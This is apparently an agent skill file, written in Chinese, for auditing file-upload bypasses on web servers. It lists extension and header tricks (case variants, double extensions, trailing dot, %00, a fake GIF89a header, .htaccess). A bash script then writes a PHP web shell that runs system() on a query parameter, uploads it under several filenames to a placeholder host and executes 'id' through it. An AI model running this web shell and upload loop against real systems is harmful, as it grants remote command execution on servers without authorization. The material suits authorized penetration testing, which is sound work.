---
name: upload-audit
description: "文件上传校验绕过评估"
---

# 文件上传绕过评估

- **先正常上传取基线**：看返回路径、大小限制和报错；再试大小写扩展（`pHp`/`phtml`）、双扩展、尾随点/`%00`、伪造 `GIF89a` 文件头与 `.htaccess`。
- **上传成功 ≠ RCE**：必须确认上传目录可执行且可从 Web 访问返回标记；同一入口最多测 2~3 类变体即止损，验证后清理文件。

```bash
printf 'GIF89a<?php echo "AEGIS_MARK"; system($_GET["c"]); ?>' > /tmp/probe.png
for name in probe.php probe.pHp probe.phtml probe.php.jpg 'probe.php.'; do
  code=$(curl -s -o /tmp/up.txt -w '%{http_code}' -m 10 -F "file=@/tmp/probe.png;filename=$name" -F "type=image/png" "http://<HOST>:<PORT>/<UPLOAD_PATH>")
  echo "$name -> $code $(head -c 100 /tmp/up.txt | tr -d '\n')"
done
curl -s -m 8 "http://<HOST>:<PORT>/<UPLOADED_URL>?c=id"
```
- **判据**：访问上传后 URL 返回 `AEGIS_MARK` 与 `uid=`，而非原样下载或 200 空回显。

